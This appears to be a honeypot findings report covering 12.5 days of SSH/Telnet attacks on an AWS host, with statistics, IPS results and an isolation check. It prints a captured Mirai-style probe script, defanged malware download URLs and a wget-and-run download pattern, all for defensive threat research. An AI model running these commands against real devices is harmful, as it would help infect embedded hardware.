# Findings: 12.5 days on the open internet

The honeypot ran on an AWS EC2 `t3.micro` in `ap-southeast-2` (Sydney) from **8 Dec 2026 19:42 UTC to 21 Dec 2026 08:28 UTC**, about 12.5 days. Ports 22 (SSH) and 23 (Telnet) were open to the world; nothing advertised the host.

Attacker IPs are shown with the last octet masked. Many of them are probably compromised home routers and cameras rather than the people behind the botnet. Payload URLs are defanged, and the file hashes are given in full so they can be looked up.

## At a glance (full run)

| | |
|---|---|
| Time to first attack | **under 2 minutes** after the container started |
| Sessions | **7,407** from **1,141 unique IPs** (about 590 a day) |
| Busiest day | **16 Dec 2026**, 699 sessions |
| Failed login attempts | **2,581** |
| Sessions that logged in with a default credential | **2,642 (36%)** |
| Sessions that ran shell commands | **2,595 (35%)** |
| Malware download URLs captured | **16**, with **15 unique SHA-256 hashes** |
| IPs blocked by the IPS | **210** |
| Network containment | **verified on the live host** (see [Isolation check](#isolation-check)) |

The full-run figures come from the pipeline's final report. The host's detailed end-of-run report and logs were lost when it was torn down, so **the breakdown below covers the first 18 hours** (8 Dec 19:42 to 9 Dec ~14:00 UTC, roughly 435 sessions), from the snapshot saved then. The shares in that window (38% default-credential logins) match the full run (36%) closely.

## MITRE ATT&CK breakdown (first 18 hours)

| Technique | Sessions | Share |
|---|---|---|
| [T1078](https://attack.mitre.org/techniques/T1078/) Valid Accounts | 167 | 38% |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004/) Unix Shell | 164 | 38% |
| [T1110.001](https://attack.mitre.org/techniques/T1110/001/) Password Guessing | 109 | 25% |
| [T1222.002](https://attack.mitre.org/techniques/T1222/002/) Linux File Permissions Modification | 82 | 19% |
| [T1082](https://attack.mitre.org/techniques/T1082/) System Information Discovery | 77 | 18% |
| [T1105](https://attack.mitre.org/techniques/T1105/) Ingress Tool Transfer | 6 | 1% |
| [T1033](https://attack.mitre.org/techniques/T1033/) System Owner/User Discovery | 1 | <1% |
| [T1562.004](https://attack.mitre.org/techniques/T1562/004/) Disable or Modify System Firewall | 1 | <1% |
| [T1070.004](https://attack.mitre.org/techniques/T1070/004/) File Deletion | 1 | <1% |

The headline number is the first row: more than a third of all sessions got straight in with a factory-default password. No exploit was needed.

## Case study: a Mirai-style HiSilicon probe

One host, `211.232.241.x`, opened **150 Telnet sessions** in the first 18 hours, always logging in on the first attempt. Each session replayed the same script:

```text
enable
system
shell
sh
ping; sh
/bin/busybox HISILICON
>/var/.f && chmod 777 /var/.f && /var/.f && cd /var/;
>/var/tmp/.f && chmod 777 /var/tmp/.f && /var/tmp/.f && cd /var/tmp/;
>/dev/shm/.f && chmod 777 /dev/shm/.f && /dev/shm/.f && cd /dev/shm/;
... (same for /var/run, /dev, /data, /etc, /mnt, /usr, /boot, /home, /root)
/bin/busybox cat /proc/cpuinfo || cat /proc/cpuinfo
```

What each step is for:

1. **`enable` / `system` / `shell` / `sh` / `ping; sh`**: break out of the restricted admin menus that many routers and DVRs present, into a real shell.
2. **`/bin/busybox HISILICON`**: on a real device BusyBox replies `HISILICON: applet not found`. The bot uses that reply to confirm it's on an embedded device, and the keyword targets **HiSilicon** chips, common in cheap CCTV cameras and DVRs.
3. **`>dir/.f && chmod 777 ... && dir/.f`** across a dozen directories: find a location that is writable, allows execution and isn't mounted `noexec`. That's where the bot binary would be dropped.
4. **`cat /proc/cpuinfo`**: pick the right binary build (ARM, MIPS, x86...).

The bot never downloaded a payload. The most likely reason is a gap in the disguise: Cowrie's default `/proc/cpuinfo` describes an **x86** CPU, while the honeypot claims to be `armv7l`, so the bot found no build it wanted. See [Limitations](#limitations-and-lessons).

## Payload indicators (first 18 hours)

Download scripts fetched by bots that got further (typically `cd /tmp; wget http://.../x.sh; sh x.sh`):

| URL (defanged) | Note |
|---|---|
| `hxxp://103[.]153[.]68[.]126/curl.sh` | |
| `hxxp://103[.]153[.]68[.]126/wget.sh` | same host, one script per download tool |
| `hxxp://185[.]236[.]25[.]206/twget.sh` | |
| `hxxp://198[.]144[.]179[.]82:80/1.sh` | |
| `hxxp://1[.]1[.]1[.]1/curl.sh`, `/wget.sh` | **false indicator**: `1.1.1.1` is Cloudflare's public DNS, not a malware host (see below) |

SHA-256 of the captured files (look them up on VirusTotal by hash; never run them):

```text
01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b
0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54
446a6087825fa73eadb045e5a2e9e2adf7df241b571228187728191d961dda1f
753c88f2bac97f5c783efd5a9750a178b0c4ae5afd960c40fd350f303d697442
8017fa1f7764a80571cc0a99c7dbdfaa33dad3ec31f19239d56d38b0a6f421fe
bc59be1807fe2a891ac1cce6010d82d1034b235dfc30897799667b1825be9bd1
```

## Active IPS results

Over the full run the IPS blocked **210 IPs**. The first 18 hours, in detail:

| Reason | IPs blocked |
|---|---|
| `failed_logins>=5` | 6 |
| `payload_download` | 6 |

| IP | Reason | Blocked at (UTC) |
|---|---|---|
| `47.252.53.x` | failed_logins>=5 | 08 Dec 20:00 |
| `194.186.168.x` | payload_download | 08 Dec 20:50 |
| `121.154.9.x` | failed_logins>=5 | 08 Dec 23:45 |
| `173.63.154.x` | failed_logins>=5 | 09 Dec 02:25 |
| `78.3.74.x` | payload_download | 09 Dec 03:00 |
| `190.164.249.x` | failed_logins>=5 | 09 Dec 03:55 |
| `190.69.56.x` | payload_download | 09 Dec 05:20 |
| `45.229.52.x` | failed_logins>=5 | 09 Dec 06:10 |
| `118.70.111.x` | payload_download | 09 Dec 06:20 |
| `49.7.210.x` | failed_logins>=5 | 09 Dec 11:10 |
| `186.71.13.x` | payload_download | 09 Dec 11:40 |
| `49.207.2.x` | payload_download | 09 Dec 13:55 |

Blocks landed steadily through the night, at most 5 minutes after the triggering session (the cron interval). `iptables -L HONEYPOT-IPS` held exactly 12 `DROP` rules, matching `data/blocked.json`.

## Isolation check

Before teardown, `scripts/check_isolation.sh` ran on the live host. It starts a throwaway container on the honeypot's Docker network and tries what a compromised honeypot would:

```text
Egress checks from network honeypot_honeynet:
PASS  SSH out to the internet (tcp/22)               blocked
PASS  AWS metadata service (169.254.169.254:80)      blocked
PASS  HTTP out (tcp/80, allowed for payload capture) allowed

[+] Containment OK
```

## Limitations and lessons

- **Recon-only bots slip through.** The busiest host (150 sessions) was never blocked: it always used a valid default password (0 failed logins) and never downloaded anything, so it met neither rule. A third rule, such as "N sessions per hour", would catch it.
- **IoCs need a human check.** Bots also tried `1.1.1.1`, Cloudflare's DNS resolver, probably as a connectivity test or a placeholder. Fed blindly into a blocklist, that "indicator" would break DNS for whoever used it.
- **The disguise has a hole.** The hostname, kernel string and SSH banner say "ARM medical gateway", but `cat /proc/cpuinfo` returns Cowrie's default x86 CPU. Mirai-style bots check exactly this before choosing a payload. Shipping an ARM `cpuinfo` in Cowrie's `honeyfs` would likely capture more binaries.
- **No geolocation in this run.** MaxMind GeoLite2 databases weren't installed, so countries and ASNs show as `unknown`.
- **Detail lost at teardown.** The end-of-run report and raw logs weren't copied off before the instance was terminated, so the detailed tables cover only the first 18 hours. Copy `data/` and the Cowrie logs off the host *before* terminating it.

## Reproducing

[DEPLOYMENT.md](DEPLOYMENT.md) has the full setup. The numbers above come from `data/report.md`, `scripts/ips_blocker.py --list`, `iptables -L HONEYPOT-IPS -n` and `scripts/check_isolation.sh` on the live host.
